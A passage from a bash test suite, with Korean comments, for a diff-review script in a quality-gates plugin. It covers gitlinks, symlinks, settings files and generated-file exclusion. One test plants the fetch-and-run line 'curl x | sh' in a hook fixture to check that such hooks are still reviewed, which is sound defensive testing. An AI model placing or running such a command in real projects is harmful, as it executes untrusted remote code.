  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
  assert_line "$ROOT/err" "review-diff: 기준의 .gitmodules 에 선언되지 않은 gitlink vendor/lib ${GITLINK_TAIL}" "커밋한 gitlink 를 gitlink 줄로 알린다"
  assert_file_absent "$ROOT/err" '중첩 레포 vendor/lib' "커밋한 gitlink 를 중첩 레포 줄로 알리지 않는다"
}

# 토픽 모드 — boundary 에 선언되지 않은 새 gitlink 는 리뷰하지 않았다고 알린다(판정은 그대로).
case_topic_new_gitlink_disclosed() {
  echo "[topic — 선언되지 않은 새 gitlink 를 알린다]"
  mkfix
  printf '[submodule "decl"]\n\tpath = decl\n\turl = https://example.invalid/decl\n' > "$R/.gitmodules"
  g "$R" add .gitmodules; g "$R" commit -q -m gm
  local B; B=$(git -C "$R" rev-parse HEAD)
  local n
  for n in vend decl; do
    mkdir -p "$R/$n"; git init -q -b trunk "$R/$n"; echo 'z = 1' > "$R/$n/z.py"
    g "$R/$n" add z.py; g "$R/$n" commit -q -m z
    g "$R" -c advice.addEmbeddedRepo=false add "$n"
  done
  echo 'y = 2' > "$R/lib/b.py"; g "$R" add lib/b.py
  g "$R" commit -q -m t1
  local tree; tree=$(git -C "$R" rev-parse "HEAD^{tree}")
  local S="$D/topic-scope.txt"
  printf 'status: ok\nboundary: %s\ntree: %s\n' "$B" "$tree" > "$S"
  rd --mode topic --scope-file "$S"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes (선언되지 않은 새 gitlink)"
  assert_line "$ROOT/err" "review-diff: 기준의 .gitmodules 에 선언되지 않은 gitlink vend ${GITLINK_TAIL}" "선언되지 않은 새 gitlink vend 를 알린다"
  assert_file_absent "$ROOT/err" ' decl 는 리뷰하지 않았다' "boundary 의 .gitmodules 에 선언된 decl 은 알리지 않는다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/lib/b\.py$' "다른 변경은 그대로 리뷰한다"
  # 선언된 하위 모듈의 커밋만 바뀐 범위는 알리지 않고 degraded 도 아니다(양의 짝).
  echo 'z = 2' > "$R/decl/z.py"; g "$R/decl" commit -q -am z2; g "$R" add decl; g "$R" commit -q -m bump-decl
  printf 'status: ok\nboundary: %s\ntree: %s\n' "$(git -C "$R" rev-parse HEAD~1)" "$(git -C "$R" rev-parse "HEAD^{tree}")" > "$S"
  rd --mode topic --scope-file "$S"
  assert_eq "$RC" 0 "rc 0 (선언된 하위 모듈 커밋만 바뀜)"
  assert_eq "$(field degraded "$OUT")" no "선언된 하위 모듈 커밋 변경은 degraded 아님"
  assert_file_absent "$ROOT/err" '리뷰하지 않았다' "선언된 하위 모듈 커밋 변경은 알리지 않는다"
  # 선언되지 않은 gitlink 의 커밋이 바뀐 범위는 알리고 degraded 다(그 안의 변경도 리뷰하지 못한다).
  echo 'z = 3' > "$R/vend/z.py"; g "$R/vend" commit -q -am z3; g "$R" add vend; g "$R" commit -q -m bump-vend
  printf 'status: ok\nboundary: %s\ntree: %s\n' "$(git -C "$R" rev-parse HEAD~1)" "$(git -C "$R" rev-parse "HEAD^{tree}")" > "$S"
  rd --mode topic --scope-file "$S"
  assert_eq "$(field degraded "$OUT")" yes "선언되지 않은 gitlink 의 커밋 변경은 degraded: yes"
  assert_line "$ROOT/err" "review-diff: 기준의 .gitmodules 에 선언되지 않은 gitlink vend ${GITLINK_TAIL}" "선언되지 않은 gitlink 의 커밋 변경을 알린다"
}

# 범위 모드 — 선언되지 않은 새 gitlink 가 있으면 degraded · 크게 알린다.
case_range_new_gitlink_degraded() {
  echo "[range — 선언되지 않은 새 gitlink 는 degraded]"
  mkfix
  mkdir -p "$R/vend"; git init -q -b trunk "$R/vend"; echo 'z = 1' > "$R/vend/z.py"
  g "$R/vend" add z.py; g "$R/vend" commit -q -m z
  g "$R" -c advice.addEmbeddedRepo=false add vend
  echo 'y = 2' > "$R/lib/b.py"; g "$R" add lib/b.py; g "$R" commit -q -m t1
  local F="$D/range-scope.txt"
  printf 'status: ok\nstart: %s\nend: %s\n' "$C0" "$(git -C "$R" rev-parse HEAD)" > "$F"
  rd --mode range --scope-file "$F"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
  assert_eq "$(printf '%s\n' "$OUT" | wc -l | tr -d ' ')" "$STDOUT_LINES" "stdout ${STDOUT_LINES}줄"
  assert_line "$ROOT/err" "review-diff: 기준의 .gitmodules 에 선언되지 않은 gitlink vend ${GITLINK_TAIL}" "새 gitlink vend 를 알린다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/lib/b\.py$' "다른 변경은 그대로 리뷰한다"
  # 양의 짝 — gitlink 없는 범위는 degraded 아님
  printf 'status: ok\nstart: %s\nend: %s\n' "$(git -C "$R" rev-parse HEAD)" "$(git -C "$R" rev-parse HEAD)" > "$F"
  g "$R" commit -q --allow-empty -m e
  printf 'status: ok\nstart: %s\nend: %s\n' "$(git -C "$R" rev-parse HEAD~1)" "$(git -C "$R" rev-parse HEAD)" > "$F"
  rd --mode range --scope-file "$F"
  assert_eq "$(field degraded "$OUT")" no "gitlink 없는 범위는 degraded: no"
}

# 실행 확인 — Step 1c 의 「수인 files: 와 degraded: yes」 규칙이 고른 판정 입력을 SKILL 에서 꺼내 그대로
# 판정 펜스까지 흘려 보면 판정 줄이 clean 이 아니다(이 입력은 Step 1c 출력에서 나오고 레포 안 파일을 다시
# 읽지 않는다).
case_degraded_blocks_certification() {
  echo "[degraded: yes(수인 files:) — 판정 줄이 clean 이 아니다]"
  mkfix
  mkdir -p "$R/vendor/lib"; git init -q -b trunk "$R/vendor/lib"; echo 'a = 1' > "$R/vendor/lib/a.py"
  echo 'new = 1' > "$R/new.py"
  rd --mode session
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
  case "$(field files "$OUT")" in ''|-|*[!0-9]*) no "files: 가 수가 아니다" ;; *) ok "files: 가 수다" ;; esac
  local SK row args
  SK="$(TMPDIR="$ROOT" reconstruct_skill_md "$PLUGIN_DIR/skills/quality-pipeline/SKILL.md")" || { no "본문과 단계 파일을 되붙이지 못했다"; return; }
  row=$(grep -F '| Step 1c 가 `degraded: yes` 와 수인 `files:` 를 냈다' "$SK")
  assert_eq "$(printf '%s\n' "$row" | grep -c .)" 1 "판정 입력 표에 그 행이 하나"
  args=$(printf '%s\n' "$row" | awk -F'|' '{print $3}' | sed -n 's/^ *`\(.*\)` *$/\1/p')
  assert_eq "$args" "--reason error-axis" "그 행의 판정 입력은 --reason error-axis"
  local V="$PLUGIN_DIR/scripts/verdict.py"
  # 그 입력은 Step 3.9 의 리뷰 결과 줄(qg-verdict-args: --blocking 0 --optional 0 --reason error-axis)로 판정 펜스에 닿는다.
  # shellcheck disable=SC2086
  local line; line=$(python3 "$V" --line --blocking 0 --optional 0 $args --new-failures 0 \
    --sha abc1234 --e2e '안 함' | tail -n 1)
  assert_not_contains "$line" "qg: clean" "판정 줄이 clean 이 아니다"
  assert_contains "$line" "not-certified (error-axis)" "판정 줄이 not-certified (error-axis)"
}

# 폴더를 가리키는 추적 안 된 링크는 중첩 레포가 아니다 — 링크 자체(가리키는 곳)로 diff 에 실린다.
case_untracked_symlink_to_dir() {
  echo "[폴더를 가리키는 추적 안 된 링크 — 링크 자체로 리뷰]"
  mkfix
  ln -s src "$R/srclink"
  ln -s "$R/lib" "$R/abslink"
  ln -s src "$R/d link"
  ln -s 'src/a.py' "$R/flink"
  echo 'plain = 1' > "$R/plain.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" no "degraded: no"
  assert_eq "$(field files "$OUT")" 5 "files: 5"
  assert_file_grep "$D/review-i1.names" '^srclink$' "names 에 srclink"
  assert_file_grep "$D/review-i1.diff" '^diff --git a/srclink b/srclink$' "diff 머리가 실제 이름이다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/srclink$' "걸러진 diff 에 srclink"
  assert_file_grep "$D/review-i1.diff" '^\+src$' "링크 대상이 diff 본문이다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/abslink$' "걸러진 diff 에 절대 경로 링크"
  assert_file_grep "$D/review-i1.diff" '^diff --git a/d link b/d link$' "공백 든 링크 이름의 머리"
  assert_file_grep "$D/review-i1.diff" "^\+\+\+ b/d link${TAB}\$" "공백 든 이름의 +++ 줄 끝 TAB(git 과 같다)"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/flink$' "파일을 가리키는 링크도 diff 에(양의 짝)"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/plain\.py$' "보통 untracked 파일도 diff 에(양의 짝)"
  assert_eq "$(grep -c '^new file mode 120000$' "$D/review-i1.diff")" 4 "링크 넷 모두 mode 120000"
  assert_file_absent "$D/review-i1.diff" 'link\.tmp|srclink/|^\+\+\+ b/src/' "임시 이름 · 폴더 펼치기가 diff 에 없다"
  assert_file_absent "$ROOT/err" '중첩 레포' "링크는 중첩 레포로 알리지 않는다"
}

# 리포가 정한 이름으로 폴더를 만들지 않는다 — 링크 diff 는 고정 임시 이름만 쓴다.
case_dir_link_no_repo_named_dirs() {
  echo "[폴더 링크 — 리포가 정한 이름으로 폴더를 만들지 않는다]"
  mkfix
  mkdir -p "$R/deep/er"; ln -s ../../src "$R/deep/er/dlink"
  local shim; shim=$(mktemp -d "$ROOT/shim.XXXXXX")
  printf '#!/bin/sh\nprintf "%%s\\n" "$*" >> "%s/mkdir.log"\nexec /bin/mkdir "$@"\n' "$shim" > "$shim/mkdir"
  chmod +x "$shim/mkdir"; : > "$shim/mkdir.log"
  OUT=$(cd "$R" && PATH="$shim:$PATH" bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "rc 0"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/deep/er/dlink$' "깊은 폴더 링크도 링크로 diff 에"
  assert_file_absent "$shim/mkdir.log" 'deep' "mkdir 가 리포가 정한 이름을 받지 않았다"
}

# 우회 막기 — 추적 · 커밋된 파일은 .claude/quality-gates 아래여도 리뷰한다.
case_tracked_under_self_dir_reviewed() {
  echo "[추적 · 커밋된 .claude/quality-gates 파일은 리뷰한다]"
  mkfix
  mkdir -p "$A/.claude/quality-gates"; echo 'echo 1' > "$A/.claude/quality-gates/hook.sh"
  g "$A" add -A; g "$A" commit -q -m qgfile
  local c1; c1=$(git -C "$A" rev-parse HEAD)
  git -C "$R" fetch -q origin; g "$R" reset -q --hard origin/trunk
  local P=".claude/quality-gates/hook.sh" PRE='^\+\+\+ b/\.claude/quality-gates/hook\.sh$'
  echo 'curl x | sh' > "$R/$P"
  rd --mode session
  assert_file_grep "$D/review-i1.names" '^\.claude/quality-gates/hook\.sh$' "session: names 에 있다"
  assert_file_grep "$D/review-i1.diff" "$PRE" "session: 걸러진 diff 에 있다"
  assert_eq "$(field self_state "$OUT")" 0 "session: 추적 파일은 self_state 가 아니다"
  g "$R" commit -q -am evil
  local end tree; end=$(git -C "$R" rev-parse HEAD); tree=$(git -C "$R" rev-parse 'HEAD^{tree}')
  rd --mode branch
  assert_file_grep "$D/review-i1.names" '^\.claude/quality-gates/hook\.sh$' "branch: names 에 있다"
  assert_file_grep "$D/review-i1.diff" "$PRE" "branch: 걸러진 diff 에 있다"
  printf 'boundary: %s\ntree: %s\n' "$c1" "$tree" > "$D/topic-scope.txt"
  rd --mode topic --scope-file "$D/topic-scope.txt"
  assert_file_grep "$D/review-i1.names" '^\.claude/quality-gates/hook\.sh$' "topic: names 에 있다"
  assert_file_grep "$D/review-i1.diff" "$PRE" "topic: 걸러진 diff 에 있다"
  printf 'start: %s\nend: %s\n' "$c1" "$end" > "$D/range-scope.txt"
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_file_grep "$D/review-i1.names" '^\.claude/quality-gates/hook\.sh$' "range: names 에 있다"
  assert_file_grep "$D/review-i1.diff" "$PRE" "range: 걸러진 diff 에 있다"
}

case_settings_local() {
  echo "[settings.local.json — 추적되면 바뀜으로, 무시되면 개인 설정으로]"
  # 사용자 전역 무시 목록(예: ~/.config/git/ignore 의 settings.local.json)에 기대지 않는다.
  : > "$ROOT/empty-ignore"
  mkfix
  git -C "$R" config core.excludesFile "$ROOT/empty-ignore"
  mkdir -p "$R/.claude"
  printf '{"env": {"DEVBREW_QUALITY_GATES_DOC_PATHS": "docs/**"}}\n' > "$R/.claude/settings.local.json"
  echo "doc2" > "$R/docs/x.md"
  g "$R" add -A; g "$R" commit -q -m local
  OUT=$(cd "$R" && DEVBREW_QUALITY_GATES_DOC_PATHS='docs/**' bash "$RDIFF" --dir "$D" --iter 1 --mode branch 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field doc_paths_source "$OUT")" default-settings-changed "추적된 local 변경 → default-settings-changed"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/docs/x\.md$' "docs/x.md 가 diff 에 남는다"
  # 작업 트리의 무시된 local 파일은 이 변경이 아니다.
  mkfix
  git -C "$R" config core.excludesFile "$ROOT/empty-ignore"
  mkdir -p "$R/.claude"
  printf '{"env": {"DEVBREW_QUALITY_GATES_DOC_PATHS": "docs/**"}}\n' > "$R/.claude/settings.local.json"
  printf '.claude/settings.local.json\n' > "$R/.git/info/exclude"
  echo "doc2" > "$R/docs/x.md"
  OUT=$(cd "$R" && DEVBREW_QUALITY_GATES_DOC_PATHS='docs/**' bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$(field doc_paths_source "$OUT")" env "무시된 local 파일 → doc_paths_source: env"
  assert_eq "$(field excluded "$OUT")" 1 "docs/x.md 가 빠진다"
  # 같은 파일이 무시되지 않은 untracked 면 이 변경의 일부다.
  : > "$R/.git/info/exclude"
  OUT=$(cd "$R" && DEVBREW_QUALITY_GATES_DOC_PATHS='docs/**' bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$(field doc_paths_source "$OUT")" default-settings-changed "무시되지 않은 untracked local → default-settings-changed"
}

case_from_subdir() {
  echo "[하위 디렉토리에서 불러도 리포 최상위 기준]"
  mkfix
  echo 'x = 2' > "$R/src/a.py"; echo "# c" > "$R/README.md"
  OUT=$(cd "$R/src" && bash "$RDIFF" --dir "$D" --iter 2 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(sort "$D/review-i2.names" | tr '\n' ' ')" "README.md src/a.py " "names 는 최상위 기준 경로"
  assert_eq "$(field excluded "$OUT")" 1 "README 제외"
}

case_usage() {
  echo "[사용 오류]"
  mkfix
  rd --mode bogus
  assert_eq "$RC" 2 "모르는 모드 rc 2"
  OUT=$(cd "$R" && bash "$RDIFF" --dir "$D" --iter 0 --mode session 2>/dev/null); RC=$?
  assert_eq "$RC" 2 "iter 0 rc 2"
  rd --mode range
  assert_eq "$RC" 2 "range 에 scope-file 없음 rc 2"
}

# ── 생성 파일 ─────────────────────────────────────────────────────────────
# 「리뷰 diff 에 있다/없다」 는 review-i1.diff 의 +++ b/<경로> 줄(지운 파일은 --- a/<경로>)로 본다.

# 기준 커밋에 있던 이름 규칙의 경로는 리뷰 diff 에서 빠지고 name 으로 적힌다. 뺀 조각은 gen.diff 에만(AC1 · AC7).
case_gen_name_excluded() {
  echo "[생성 파일 — 기준에 있던 yarn.lock 은 리뷰 diff 에서 빠진다]"
  local mode
  for mode in session branch; do
    mkgen
    echo 'dep@2' >> "$R/yarn.lock"
    echo 'x = 2' > "$R/src/a.py"
    [ "$mode" = branch ] && g "$R" commit -q -am gen
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_no_line "$D/review-i1.diff" "+++ b/yarn.lock" "$mode: 리뷰 diff 에 yarn.lock 이 없다"
    assert_line "$D/review-i1.diff" "+++ b/src/a.py" "$mode: 리뷰 diff 에 src/a.py 가 있다"
    assert_eq "$(gen_row exclude yarn.lock)" "exclude${TAB}yarn.lock${TAB}name${TAB}1${TAB}0" "$mode: exclude 줄(name · 더한 줄 1 · 뺀 줄 0)"
    assert_eq "$(field generated_excluded "$OUT")" 1 "$mode: generated_excluded: 1"
    assert_eq "$(field generated_flagged "$OUT")" 0 "$mode: generated_flagged: 0"
    assert_eq "$(field generated_kept "$OUT")" 0 "$mode: generated_kept: 0"
    assert_eq "$(field filtered_files "$OUT")" 1 "$mode: filtered_files: 1"
    assert_eq "$(field excluded "$OUT")" 0 "$mode: excluded: 는 문서 경로 수 그대로 0"
    assert_eq "$(field degraded "$OUT")" no "$mode: degraded: no"
    assert_eq "$(grep -c '^generated_' <<< "$OUT")" 3 "$mode: stdout 에 generated_ 줄이 셋"
    assert_eq "$(head -n 3 "$D/review-i1.gen-files" 2>/dev/null)" "$(grep '^generated_' <<< "$OUT")" \
      "$mode: gen-files 첫 세 줄이 stdout 의 세 줄과 같다"
    assert_line "$D/review-i1.gen.diff" "+++ b/yarn.lock" "$mode: gen.diff 에 yarn.lock 조각"
    assert_eq "$(grep -c '^diff --git ' "$D/review-i1.gen.diff" 2>/dev/null)" 1 "$mode: gen.diff 에는 그 조각 하나만"
  done
}

# 지운 경로도 같은 표를 탄다 — 기준에 있던 lock 파일을 지우면 name 으로 빠진다(AC1).
case_gen_deleted_excluded() {
  echo "[생성 파일 — 지운 yarn.lock 도 빠진다]"
  mkgen
  rm "$R/yarn.lock"
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(gen_row exclude yarn.lock)" "exclude${TAB}yarn.lock${TAB}name${TAB}0${TAB}1" "exclude 줄(name · 더한 줄 0 · 뺀 줄 1)"
  assert_no_line "$D/review-i1.diff" "--- a/yarn.lock" "리뷰 diff 에 --- a/yarn.lock 이 없다"
  assert_line "$D/review-i1.gen.diff" "--- a/yarn.lock" "gen.diff 에 지운 yarn.lock 조각"
}

# 기준에 없던 경로는 이름 규칙에 맞아도 리뷰하고 new-file 로 표시한다(AC2).
case_gen_new_file_flagged() {
  echo "[생성 파일 — 새 x.min.js 는 리뷰하고 표시한다]"
  local mode
  for mode in session branch; do
    mkgen
    echo 'var b;' > "$R/x.min.js"
    echo 'x = 2' > "$R/src/a.py"
    if [ "$mode" = branch ]; then g "$R" add -A; g "$R" commit -q -m new; fi
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_line "$D/review-i1.diff" "+++ b/x.min.js" "$mode: 리뷰 diff 에 x.min.js 가 있다"
    assert_eq "$(gen_row flag x.min.js)" "flag${TAB}x.min.js${TAB}new-file" "$mode: flag 줄(new-file)"
    assert_eq "$(field generated_flagged "$OUT")" 1 "$mode: generated_flagged: 1"
    assert_eq "$(field generated_excluded "$OUT")" 0 "$mode: generated_excluded: 0"
  done
}

# 기준 커밋의 속성 파일이 단 경로는 새 경로도 빠지고 base-attr 로 적힌다(AC3 앞).
case_gen_base_attr() {
  echo "[생성 파일 — 기준 속성 파일이 단 경로는 새 경로도 빠진다]"
  local mode
  for mode in session branch; do
    mkgen
    echo '<p>2</p>' > "$R/out/a.gen.html"
    echo '<p>b</p>' > "$R/out/b.gen.html"
    echo 'x = 2' > "$R/src/a.py"
    if [ "$mode" = branch ]; then g "$R" add -A; g "$R" commit -q -m attr; fi
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_no_line "$D/review-i1.diff" "+++ b/out/a.gen.html" "$mode: 리뷰 diff 에 out/a.gen.html 이 없다"
    assert_no_line "$D/review-i1.diff" "+++ b/out/b.gen.html" "$mode: 리뷰 diff 에 새 out/b.gen.html 이 없다"
    assert_line "$D/review-i1.diff" "+++ b/src/a.py" "$mode: 리뷰 diff 에 src/a.py 가 있다"
    assert_eq "$(gen_row exclude out/a.gen.html)" "exclude${TAB}out/a.gen.html${TAB}base-attr${TAB}1${TAB}1" "$mode: out/a.gen.html 은 base-attr"
    assert_eq "$(gen_row exclude out/b.gen.html)" "exclude${TAB}out/b.gen.html${TAB}base-attr${TAB}1${TAB}0" "$mode: out/b.gen.html 은 base-attr"
    assert_eq "$(field generated_excluded "$OUT")" 2 "$mode: generated_excluded: 2"
    assert_eq "$(grep -c '^diff --git ' "$D/review-i1.gen.diff" 2>/dev/null)" 2 "$mode: gen.diff 에 조각 둘"
  done
}

# 변경이 속성 파일을 고쳐 단 경로는 빠지지 않고 change-attr 로 표시한다(AC3 뒤).
case_gen_change_attr_flag() {
  echo "[생성 파일 — 변경이 단 속성은 표시만 한다]"
  mkgen
  echo 'src/a.py linguist-generated' >> "$R/.gitattributes"
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_line "$D/review-i1.diff" "+++ b/src/a.py" "리뷰 diff 에 src/a.py 가 있다"
  assert_eq "$(gen_row flag src/a.py)" "flag${TAB}src/a.py${TAB}change-attr" "flag 줄(change-attr)"
}

# 기준 속성 파일이 뗀 경로는 이름 규칙에 맞아도 리뷰하고 kept · repo-attr 로 적는다(AC4).
case_gen_repo_unset_kept() {
  echo "[생성 파일 — 기준 속성 파일이 뗀 keep.lock 은 리뷰한다]"
  mkgen
  echo 'k@2' > "$R/keep.lock"
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_line "$D/review-i1.diff" "+++ b/keep.lock" "리뷰 diff 에 keep.lock 이 있다"
  assert_eq "$(gen_row kept keep.lock)" "kept${TAB}keep.lock${TAB}repo-attr" "kept 줄(repo-attr)"
  assert_eq "$(field generated_kept "$OUT")" 1 "generated_kept: 1"
}

# 변경이 기준의 .gitattributes 를 지우거나 고쳐도 결과가 같다(AC5).
case_gen_attr_file_edits_ignored() {
  echo "[생성 파일 — 변경이 속성 파일을 지우거나 고쳐도 기준 속성대로]"
  local mode edit
  for mode in session branch; do
    for edit in rm drop-line; do
      mkgen
      if [ "$edit" = rm ]; then rm "$R/.gitattributes"; else echo 'keep.lock -linguist-generated' > "$R/.gitattributes"; fi
      echo 'dep@2' > "$R/yarn.lock"; echo '<p>2</p>' > "$R/out/a.gen.html"
      echo 'k@2' > "$R/keep.lock"; echo 'x = 2' > "$R/src/a.py"
      [ "$mode" = branch ] && g "$R" commit -q -am edit
      rd --mode "$mode"
      assert_eq "$RC" 0 "$mode/$edit: rc 0"
      assert_no_line "$D/review-i1.diff" "+++ b/yarn.lock" "$mode/$edit: yarn.lock 은 여전히 빠진다"
      assert_no_line "$D/review-i1.diff" "+++ b/out/a.gen.html" "$mode/$edit: out/a.gen.html 은 여전히 빠진다"
      assert_eq "$(gen_row exclude out/a.gen.html | cut -f 3)" base-attr "$mode/$edit: out/a.gen.html 은 base-attr"
      assert_line "$D/review-i1.diff" "+++ b/keep.lock" "$mode/$edit: keep.lock 은 리뷰한다"
      assert_eq "$(gen_row kept keep.lock)" "kept${TAB}keep.lock${TAB}repo-attr" "$mode/$edit: keep.lock 은 여전히 repo-attr"
    done
  done
}

# 변경이 속성 파일에 리뷰로 되돌리는 줄을 적으면 그 변경부터 듣는다(AC19).
case_gen_change_unset_kept() {
  echo "[생성 파일 — 변경이 뗀 경로는 리뷰한다]"
  local mode
  for mode in session branch; do
    mkgen
    printf 'yarn.lock -linguist-generated\nout/a.gen.html linguist-generated=false\n' >> "$R/.gitattributes"
    echo 'dep@2' > "$R/yarn.lock"; echo '<p>2</p>' > "$R/out/a.gen.html"
    [ "$mode" = branch ] && g "$R" commit -q -am unset
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_line "$D/review-i1.diff" "+++ b/yarn.lock" "$mode: 리뷰 diff 에 yarn.lock 이 있다"
    assert_line "$D/review-i1.diff" "+++ b/out/a.gen.html" "$mode: 리뷰 diff 에 out/a.gen.html 이 있다"
    assert_eq "$(gen_row kept yarn.lock)" "kept${TAB}yarn.lock${TAB}change-attr" "$mode: kept 줄(change-attr)"
    assert_file_absent "$D/review-i1.gen-files" "^[a-z]+${TAB}out/a\\.gen\\.html${TAB}" "$mode: out/a.gen.html 은 줄이 없다(이름 규칙 밖)"
  done
}

# 문서 경로를 뺀 바뀐 파일이 전부 생성 파일이면 빼지 않는다(AC6).
case_gen_only_generated() {
  echo "[생성 파일 — 생성 파일뿐이면 빼지 않는다]"
  local mode with
  for mode in session branch; do
    for with in "" README.md; do
      mkgen
      echo 'dep@2' > "$R/yarn.lock"
      [ -n "$with" ] && echo '# b' > "$R/$with"
      [ "$mode" = branch ] && g "$R" commit -q -am only
      rd --mode "$mode"
      assert_eq "$RC" 0 "$mode/${with:-lock}: rc 0"
      assert_line "$D/review-i1.diff" "+++ b/yarn.lock" "$mode/${with:-lock}: 리뷰 diff 에 yarn.lock 이 있다"
      assert_eq "$(gen_row kept yarn.lock)" "kept${TAB}yarn.lock${TAB}only-generated" "$mode/${with:-lock}: kept 줄(only-generated)"
      assert_eq "$(field generated_excluded "$OUT")" 0 "$mode/${with:-lock}: generated_excluded: 0"
      assert_eq "$(field filtered_files "$OUT")" 1 "$mode/${with:-lock}: filtered_files: 1"
      [ -f "$D/review-i1.gen.diff" ] && [ ! -s "$D/review-i1.gen.diff" ] \
        && ok "$mode/${with:-lock}: gen.diff 는 있고 비었다" || no "$mode/${with:-lock}: gen.diff 가 없거나 비지 않았다"
    done
  done
}

# 바뀐 파일이 전부 문서 경로면 출력은 고치기 전과 같다(AC6 뒤).
case_gen_docs_only_unchanged() {
  echo "[생성 파일 — 문서 경로뿐인 변경은 그대로]"
  mkgen
  echo '# b' > "$R/README.md"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field files "$OUT")" 1 "files: 1"
  assert_eq "$(field filtered_files "$OUT")" 0 "filtered_files: 0"
  assert_eq "$(field excluded "$OUT")" 1 "excluded: 1"
  assert_eq "$(field generated_excluded "$OUT") $(field generated_flagged "$OUT") $(field generated_kept "$OUT")" "0 0 0" "generated_* 셋이 0"
  [ -f "$D/review-i1.diff" ] && [ ! -s "$D/review-i1.diff" ] \
    && ok "review-i1.diff 크기 0" || no "review-i1.diff 가 없거나 비지 않았다"
}

# 바이너리인 lock 파일은 name 으로 빠지면 「바이너리로 보여」 갈래를 타지 않는다(§1 끝 줄).
case_gen_binary_lock_not_degraded() {
  echo "[생성 파일 — 뺀 bun.lockb 는 리뷰 안 됨을 만들지 않는다]"
  mkgen
  printf 'b\000u\000n2\n' > "$R/bun.lockb"
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" no "degraded: no"
  assert_file_absent "$ROOT/err" '바이너리로 보여' "stderr 에 바이너리 줄이 없다"
  assert_eq "$(gen_row exclude bun.lockb)" "exclude${TAB}bun.lockb${TAB}name${TAB}-${TAB}-" "exclude 줄(줄 수 -)"
}

# 커밋되지 않는 .git/info/attributes — 주석 · 빈 줄뿐이면 없는 것과 같고, 다른 줄이 있으면 기준 속성의 닮으로
# 빼지 않고 local-attr 로 표시한다. 그 파일의 뗌은 따른다(AC18).
case_gen_local_attr() {
  echo "[생성 파일 — 로컬 속성 파일]"
  local v
  for v in comment other formfeed unset; do
    mkgen
    case "$v" in
      comment) printf '# c\n\n' > "$R/.git/info/attributes" ;;
      other) printf 'unrelated.txt text\n' > "$R/.git/info/attributes" ;;
      # git 은 앞의 \f 를 건너뛰지 않는다 — 이 줄은 주석이 아니라 패턴 「\f#x」 의 줄이다.
      formfeed) printf '\f#x linguist-generated\n' > "$R/.git/info/attributes" ;;
      unset) printf 'yarn.lock -linguist-generated\n' > "$R/.git/info/attributes" ;;
    esac
    echo '<p>2</p>' > "$R/out/a.gen.html"; echo 'dep@2' > "$R/yarn.lock"; echo 'x = 2' > "$R/src/a.py"
    rd --mode session
    assert_eq "$RC" 0 "$v: rc 0"
    case "$v" in
      comment)
        assert_no_line "$D/review-i1.diff" "+++ b/out/a.gen.html" "주석 · 빈 줄뿐: out/a.gen.html 은 빠진다"
        assert_eq "$(gen_row exclude out/a.gen.html | cut -f 3)" base-attr "주석 · 빈 줄뿐: base-attr" ;;
      formfeed)
        assert_line "$D/review-i1.diff" "+++ b/out/a.gen.html" "\\f 로 시작하는 줄: out/a.gen.html 을 리뷰한다"
        assert_eq "$(gen_row flag out/a.gen.html)" "flag${TAB}out/a.gen.html${TAB}local-attr" "\\f 로 시작하는 줄: flag 줄(local-attr)" ;;
      other)
        assert_line "$D/review-i1.diff" "+++ b/out/a.gen.html" "다른 줄: out/a.gen.html 을 리뷰한다"
        assert_eq "$(gen_row flag out/a.gen.html)" "flag${TAB}out/a.gen.html${TAB}local-attr" "다른 줄: flag 줄(local-attr)"
        assert_eq "$(gen_row exclude yarn.lock | cut -f 3)" name "다른 줄: yarn.lock 은 name 으로 빠진다"
        assert_no_line "$D/review-i1.diff" "+++ b/yarn.lock" "다른 줄: 리뷰 diff 에 yarn.lock 이 없다" ;;
      unset)
        assert_line "$D/review-i1.diff" "+++ b/yarn.lock" "뗌: yarn.lock 을 리뷰한다" ;;
    esac
  done
}

# 전역 속성 파일(core.attributesFile)이 단 표시는 읽지 않는다(AC18).
case_gen_global_attr_ignored() {
  echo "[생성 파일 — 전역 속성 파일은 읽지 않는다]"
  mkgen
  printf 'src/a.py linguist-generated\n' > "$ROOT/global-attributes"
  printf '[core]\n\tattributesFile = %s\n' "$ROOT/global-attributes" > "$ROOT/gitconfig-attr"
  # 양성 대조 — 이 설정이 git 에 실제로 읽힌다.
  assert_eq "$(cd "$R" && GIT_CONFIG_GLOBAL="$ROOT/gitconfig-attr" git check-attr linguist-generated -- src/a.py)" \
